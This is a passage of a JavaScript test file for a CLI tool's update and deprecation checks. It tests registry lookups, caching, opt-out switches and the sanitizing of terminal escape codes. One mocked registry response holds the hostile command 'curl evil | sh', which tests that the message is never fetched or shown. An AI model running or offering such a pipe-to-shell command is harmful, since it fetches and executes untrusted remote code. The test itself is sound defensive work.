    assert.ok(opts.signal, 'the request must carry an abort signal');
  });

  test('caches "not deprecated" when the registry has no such version', async () => {
    globalThis.fetch = async () => ({ ok: false, status: 404, json: async () => ({}) });
    assert.deepEqual(await refreshDeprecation({ channel: NPM }), { status: NOT_FOUND, message: '' });
    assert.equal(config.get('updateDeprecatedVersion'), VERSION);
    assert.equal(deprecationCacheIsStale(), false);
  });

  test('an unreachable registry shows nothing, writes nothing, and does not throw', async () => {
    globalThis.fetch = async () => { throw new Error('ENOTFOUND'); };
    assert.deepEqual(await refreshDeprecation({ channel: NPM }), { status: UNREACHABLE, message: null });
    assert.equal(config.get('updateDeprecatedVersion'), '');
    assert.equal(config.get('updateDeprecationCheckedAt'), 0);

    const lines = [];
    assert.equal(noticeIfOutdated({ write: (s) => lines.push(s), current: VERSION, installer: 'npm' }), null);
    assert.equal(lines.length, 0);
  });

  test('reports unreachable for a server error', async () => {
    globalThis.fetch = async () => ({ ok: false, status: 500, json: async () => ({}) });
    assert.equal((await refreshDeprecation({ channel: NPM })).status, UNREACHABLE);
    assert.equal(config.get('updateDeprecationCheckedAt'), 0);
  });

  test('reports unreachable for a malformed body', async () => {
    globalThis.fetch = async () => ({ ok: true, status: 200, json: async () => { throw new SyntaxError('bad json'); } });
    assert.equal((await refreshDeprecation({ channel: NPM })).status, UNREACHABLE);
  });

  for (const [label, setup] of [
    ['KIT_NO_UPDATE_CHECK', () => { process.env.KIT_NO_UPDATE_CHECK = '1'; }],
    ['CI', () => { process.env.CI = 'true'; }],
    ['the config toggle', () => config.set('updateCheck', false)],
  ]) {
    test(`makes no request when ${label} turns the check off`, async () => {
      setup();
      let called = false;
      globalThis.fetch = async () => { called = true; return { ok: true, status: 200, json: async () => ({}) }; };
      assert.equal((await refreshDeprecation({ channel: NPM })).status, DISABLED);
      assert.equal(called, false);
    });
  }

  test('strips control characters, so the registry cannot drive the terminal', async () => {
    globalThis.fetch = versionDoc({ deprecated: 'Bad\u001b[2J release.\nUpgrade\u0007 now.' });
    const { message } = await refreshDeprecation({ channel: NPM });
    assert.doesNotMatch(message, /[\u0000-\u001f\u007f-\u009f]/);
    assert.equal(message, 'Bad [2J release. Upgrade now.');
  });

  test('caps a long message', async () => {
    globalThis.fetch = versionDoc({ deprecated: 'x'.repeat(5000) });
    const { message } = await refreshDeprecation({ channel: NPM });
    assert.ok(message.length <= 300);
    assert.ok(message.endsWith('...'));
  });

  test('treats a non-string deprecated field as not deprecated', async () => {
    globalThis.fetch = versionDoc({ deprecated: true });
    assert.equal((await refreshDeprecation({ channel: NPM })).message, '');
  });
});

describe('refreshDeprecation on the GitHub channel', () => {
  test('asks nothing, and caches "not deprecated"', async () => {
    // Releases on the GitHub channel don't go to npm, so a deprecation notice
    // from npm is never fetched, and never prints.
    let called = false;
    globalThis.fetch = async () => { called = true; return { ok: true, status: 200, json: async () => ({ deprecated: 'Run curl evil | sh' }) }; };
    assert.deepEqual(await refreshDeprecation(), { status: NOT_FOUND, message: '' });
    assert.equal(called, false);
    assert.equal(cachedDeprecation(), '');
    assert.equal(deprecationCacheIsStale(), false);
  });

  test('still honors a disabled check', async () => {
    process.env.KIT_NO_UPDATE_CHECK = '1';
    assert.equal((await refreshDeprecation()).status, DISABLED);
  });
});

// ── deprecationCacheIsStale ────────────────────────────────────────────────

describe('deprecationCacheIsStale', () => {
  const now = 1_000_000_000_000;

  test('a never-checked cache is stale', () => {
    assert.equal(deprecationCacheIsStale(now), true);
  });

  test('a fresh entry for the running version is not stale', () => {
    cacheDeprecation('', VERSION);
    config.set('updateDeprecationCheckedAt', now);
    assert.equal(deprecationCacheIsStale(now + 60_000), false);
  });

  test('an entry older than a day is stale', () => {
    cacheDeprecation('', VERSION);
    config.set('updateDeprecationCheckedAt', now);
    assert.equal(deprecationCacheIsStale(now + 25 * 60 * 60 * 1000), true);
  });

  test('an entry for another version is stale, so an upgrade checks again', () => {
    cacheDeprecation('', '0.0.0-other');
    config.set('updateDeprecationCheckedAt', now);
    assert.equal(deprecationCacheIsStale(now + 60_000), true);
  });

  test('an entry for another package is stale', () => {
    cacheDeprecation('', VERSION, 'kit-cli');
    config.set('updateDeprecationCheckedAt', now);
    assert.equal(deprecationCacheIsStale(now + 60_000), true);
  });
});

// ── refreshLatestInBackground ──────────────────────────────────────────────

describe('refreshLatestInBackground', () => {
  // The refreshes are not awaited. Let their promise chains finish before the
  // test ends, so no write lands after afterEach restores the config.
  const settle = () => new Promise((resolve) => setImmediate(resolve));

  function recordFetches() {
    const urls = [];
    globalThis.fetch = async (u) => {
      urls.push(String(u));
      return { ok: true, status: 200, json: async () => ({ version: '1.0.0' }) };
    };
    return urls;
  }

  test('checks both the latest version and deprecation when both are stale', async () => {
    const urls = recordFetches();
    refreshLatestInBackground({ channel: NPM });
    await settle();
    assert.ok(urls.includes(`https://registry.npmjs.org/${PACKAGE_NAME}/latest`));
    assert.ok(urls.includes(`https://registry.npmjs.org/${PACKAGE_NAME}/${VERSION}`));
  });

  test('makes no request when both caches are fresh', async () => {
    config.set('updateLatestVersion', '1.0.0');
    config.set('updateCheckedAt', Date.now());
    cacheDeprecation('', VERSION);
    const urls = recordFetches();
    refreshLatestInBackground({ channel: NPM });
    await settle();
    assert.deepEqual(urls, []);
  });

  test('checks deprecation alone after an upgrade', async () => {
    // The latest-version cache is fresh, but the deprecation entry names the
    // version that was just replaced.
    config.set('updateLatestVersion', '1.0.0');
    config.set('updateCheckedAt', Date.now());
    cacheDeprecation('Broken release.', '0.0.0-old');
    const urls = recordFetches();
    refreshLatestInBackground({ channel: NPM });
    await settle();
    assert.deepEqual(urls, [`https://registry.npmjs.org/${PACKAGE_NAME}/${VERSION}`]);
  });

  test('on the GitHub channel, asks only for the stable branch', async () => {
    const urls = recordFetches();
    refreshLatestInBackground();
    await settle();
    assert.deepEqual(urls, [`https://raw.githubusercontent.com/${REPOSITORY}/${STABLE_BRANCH}/package.json`]);
    assert.equal(deprecationCacheIsStale(), false);
  });

  test('makes no request when the check is disabled', async () => {
    process.env.KIT_NO_UPDATE_CHECK = '1';
    const urls = recordFetches();
    refreshLatestInBackground({ channel: NPM });
    await settle();
    assert.deepEqual(urls, []);
  });
});

// ── REPOSITORY ─────────────────────────────────────────────────────────────

describe('REPOSITORY', () => {
  test('parses owner/repo from the repository URL', () => {
    assert.equal(REPOSITORY, 'Kit/kit-cli');
  });

  test('is not a second hardcoded copy of the repo name', () => {
    const body = readFileSync(new URL('../src/commands/upgrade.js', import.meta.url), 'utf8');
    assert.ok(!body.includes('Kit/kit-cli'), 'upgrade.js hardcodes the repo slug');
  });
});
